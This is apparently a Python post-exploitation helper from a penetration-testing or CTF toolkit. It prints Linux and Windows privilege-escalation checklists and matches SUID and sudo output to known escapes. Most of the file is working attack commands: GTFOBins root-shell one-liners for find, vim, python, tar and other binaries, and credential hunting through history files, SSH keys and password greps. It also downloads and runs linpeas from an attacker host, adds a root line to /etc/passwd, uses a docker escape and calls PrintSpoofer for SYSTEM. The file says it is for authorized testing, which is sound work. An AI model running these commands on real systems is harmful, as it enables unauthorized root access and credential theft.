#!/usr/bin/env python3
"""Gauntlet post-exploitation helper — once you have a shell on an AUTHORIZED box,
turn "I'm in" into "here's the flag": the enumeration + privilege-escalation checklist
(your roadmap Phase 5-6), and GTFOBins matching on what you find.

It NEVER touches a target. It prints commands for YOU to run on your shell, and
analyzes enumeration output you paste back. Authorized engagements / CTF only
(docs/SCOPE.md).

Usage:
  python3 engage/postex.py                    # the Linux enum + privesc checklist
  python3 engage/postex.py --os windows       # Windows quick-reference
  python3 engage/postex.py --suid suid.txt    # advise on `find / -perm -4000 -type f` output
  python3 engage/postex.py --sudo sudo.txt    # advise on `sudo -l` output
"""
from __future__ import annotations

import argparse
import re
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import resources  # noqa: E402  (local webshells / privesc tools)

# GTFOBins-style escapes (public, well-known). {} are the common CTF privesc binaries.
GTFO: dict[str, dict[str, str]] = {
    "find":    {"sudo": r"sudo find . -exec /bin/sh \; -quit", "suid": r"find . -exec /bin/sh -p \; -quit"},
    "bash":    {"sudo": "sudo bash", "suid": "bash -p"},
    "sh":      {"suid": "sh -p"},
    "vim":     {"sudo": "sudo vim -c ':!/bin/sh'", "suid": "vim -c ':!/bin/sh -p'"},
    "vi":      {"sudo": "sudo vi -c ':!/bin/sh'"},
    "nano":    {"sudo": "sudo nano  # ^R ^X, then: reset; sh 1>&0 2>&0"},
    "less":    {"sudo": "sudo less /etc/profile  # then: !/bin/sh"},
    "more":    {"sudo": "sudo more /etc/profile  # then: !/bin/sh"},
    "man":     {"sudo": "sudo man man  # then: !/bin/sh"},
    "awk":     {"sudo": "sudo awk 'BEGIN {system(\"/bin/sh\")}'", "suid": "awk 'BEGIN {system(\"/bin/sh\")}'"},
    "python":  {"sudo": "sudo python -c 'import os; os.system(\"/bin/sh\")'",
                "suid": "python -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"},
    "python3": {"sudo": "sudo python3 -c 'import os; os.system(\"/bin/sh\")'",
                "suid": "python3 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"},
    "perl":    {"sudo": "sudo perl -e 'exec \"/bin/sh\";'",
                "suid": "perl -e 'use POSIX qw(setuid); setuid(0); exec \"/bin/sh\";'"},
    "env":     {"sudo": "sudo env /bin/sh", "suid": "env /bin/sh -p"},
    "nmap":    {"sudo": "sudo nmap --interactive  # then: !sh   (old nmap only)",
                "suid": "nmap --interactive  # then: !sh   (old nmap only)"},
    "tar":     {"sudo": "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"},
    "cp":      {"sudo": "# sudo cp: overwrite a root file, e.g. add a root line to /etc/passwd"},
    "ftp":     {"sudo": "sudo ftp  # then: !/bin/sh"},
    "pkexec":  {"suid": "# CVE-2021-4034 (PwnKit) if unpatched — fetch the public PoC"},
}

# standard SUID bins that are NOT a finding (so UNUSUAL ones stand out)
NORMAL_SUID = {"passwd", "chsh", "chfn", "newgrp", "gpasswd", "sudo", "su", "mount",
               "umount", "ping", "ping6", "fusermount", "fusermount3", "pkexec", "ntfs-3g",
               "dbus-daemon-launch-helper", "polkit-agent-helper-1", "ssh-keysign",
               "chrome-sandbox", "snap-confine", "vmware-user-suid-wrapper"}

LINUX_CHECKLIST = [
    ("Who / where am I", [
        "id; whoami; hostname; uname -a; cat /etc/os-release",
    ]),
    ("Flags first (CTF)", [
        r"find / \( -name user.txt -o -name root.txt -o -name '*flag*' \) 2>/dev/null",
        "cat /home/*/user.txt /root/root.txt 2>/dev/null",
    ]),
    ("Users, creds & secrets", [
        "cat /etc/passwd; ls -la /home",
        "cat ~/.bash_history ~/.*_history 2>/dev/null",
        r"find / \( -name '*.env' -o -name 'id_rsa' -o -name 'wp-config.php' -o -name '*.bak' \) 2>/dev/null",
        "grep -rinE 'password|passwd|secret|api[_-]?key' /var/www /etc /opt 2>/dev/null | head",
    ]),
    ("Network (pivots)", [
        "ip a; ss -tulpn; cat /etc/hosts",
    ]),
    ("Automated enum", [
        "# serve from Kali: python3 -m http.server 8000 ; on target: wget http://LHOST:8000/linpeas.sh -O /tmp/l.sh; chmod +x /tmp/l.sh; /tmp/l.sh | tee /tmp/l.out",
    ]),
    ("PRIVESC → sudo", [
        "sudo -l     # then: python3 engage/postex.py --sudo <(sudo -l)",
    ]),
    ("PRIVESC → SUID", [
        "find / -perm -4000 -type f 2>/dev/null   # then: postex.py --suid that-output",
    ]),
    ("PRIVESC → cron", [
        "cat /etc/crontab; ls -la /etc/cron.d /etc/cron.daily; crontab -l 2>/dev/null",
        "# a world-writable script a root cron runs = root",
    ]),
    ("PRIVESC → groups & writable", [
        "id   # docker/lxd/disk group = root:  docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
        "ls -la /etc/passwd   # world-writable -> add a root user (openssl passwd)",
    ]),
    ("PRIVESC → kernel (last resort)", [
        "uname -r   # then: searchsploit \"linux kernel <version>\"  (can crash the box)",
    ]),
]

WINDOWS_CHECKLIST = [
    ("Token privileges (often instant win)", [
        "whoami /priv   # SeImpersonate/SeAssignPrimaryToken -> PrintSpoofer.exe -i -c cmd (SYSTEM)",
    ]),
    ("Who / what", ["whoami /all; net user; net localgroup administrators; systeminfo"]),
    ("Flags", ["type C:\\Users\\*\\Desktop\\user.txt; type C:\\Users\\Administrator\\Desktop\\root.txt"]),
    ("Services & config", [
        "wmic service get name,pathname,startmode | findstr /i auto | findstr /i /v \"c:\\windows\"  # unquoted path",
        "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated",
    ]),
    ("Automated enum", ["winPEASx64.exe > winpeas.txt"]),
]


def checklist_md(os_: str = "linux") -> str:
    sections = WINDOWS_CHECKLIST if os_ == "windows" else LINUX_CHECKLIST
    out = [f"# Post-exploitation checklist ({os_})", "",
           "> Authorized / CTF only. Run these on YOUR shell; paste output back to the --suid/--sudo advisors.", ""]
    for title, cmds in sections:
        out.append(f"## {title}")
        for c in cmds:
            out.append(f"    {c}")
        out.append("")
    extras = []
    ws = resources.webshells()
    if ws:
        extras.append(f"webshell to drop after upload/RCE: `{ws[0]}`")
    if os_ == "windows" and resources.res("WindowsPrivilegeEscalation/PrintSpoofer"):
        extras.append(f"SeImpersonate -> SYSTEM: PrintSpoofer in "
                      f"`{resources.res('WindowsPrivilegeEscalation/PrintSpoofer')}`")
    elif os_ != "windows" and resources.res("LinuxPrivilegeEscalation"):
        extras.append(f"privesc references: `{resources.res('LinuxPrivilegeEscalation')}`")
    if extras:
        out += ["## Local arsenal", ""] + [f"- {e}" for e in extras] + [""]
    return "\n".join(out) + "\n"


def match_suid(lines: list[str]) -> str:
    out = ["# SUID analysis", ""]
    hits, unusual = [], []
    for ln in lines:
        path = ln.strip().split()[-1] if ln.strip() else ""
        if not path.startswith("/"):
            continue
        name = Path(path).name
        if name in GTFO and "suid" in GTFO[name]:
            hits.append(f"- 🎯 **{path}** — exploitable:  `{GTFO[name]['suid']}`")
        elif name not in NORMAL_SUID:
            unusual.append(f"- ❓ **{path}** — non-standard SUID: `strings {path}` for called binaries "
                           f"(PATH hijack?), and check https://gtfobins.github.io/#{name}")
    if hits:
        out += ["## GTFOBins SUID escapes", *hits, ""]
    if unusual:
        out += ["## Unusual SUID — investigate", *unusual, ""]
    if not hits and not unusual:
        out.append("No exploitable or unusual SUID binaries spotted.")
    return "\n".join(out) + "\n"


def match_sudo(text: str) -> str:
    out = ["# sudo -l analysis", ""]
    if re.search(r"\(ALL(\s*:\s*ALL)?\)\s+ALL", text):
        out.append("- 🎯 **(ALL) ALL** — full root:  `sudo su`  or  `sudo bash`\n")
    found = False
    for path in re.findall(r"/[\w./-]+", text):
        name = Path(path).name
        if name in GTFO and "sudo" in GTFO[name]:
            cmd = GTFO[name]["sudo"].replace(f"sudo {name}", f"sudo {path}", 1)
            out.append(f"- 🎯 **{path}** — escape:  `{cmd}`")
            found = True
    if re.search(r"NOPASSWD", text):
        out.append("\n- note: **NOPASSWD** entries need no password.")
    if not found:
        out.append("No GTFOBins-known sudo binary matched — check each allowed binary on "
                   "https://gtfobins.github.io and look for env_keep / LD_PRELOAD, wildcards, or scripts.")
    return "\n".join(out) + "\n"


def main() -> int:
    p = argparse.ArgumentParser(description="Gauntlet post-ex / privesc helper (authorized use only)")
    p.add_argument("--os", choices=["linux", "windows"], default="linux")
    p.add_argument("--suid", type=Path, help="file with `find / -perm -4000 -type f` output")
    p.add_argument("--sudo", type=Path, help="file with `sudo -l` output")
    args = p.parse_args()
    if args.suid:
        print(match_suid(args.suid.read_text().splitlines()))
    elif args.sudo:
        print(match_sudo(args.sudo.read_text()))
    else:
        print(checklist_md(args.os))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
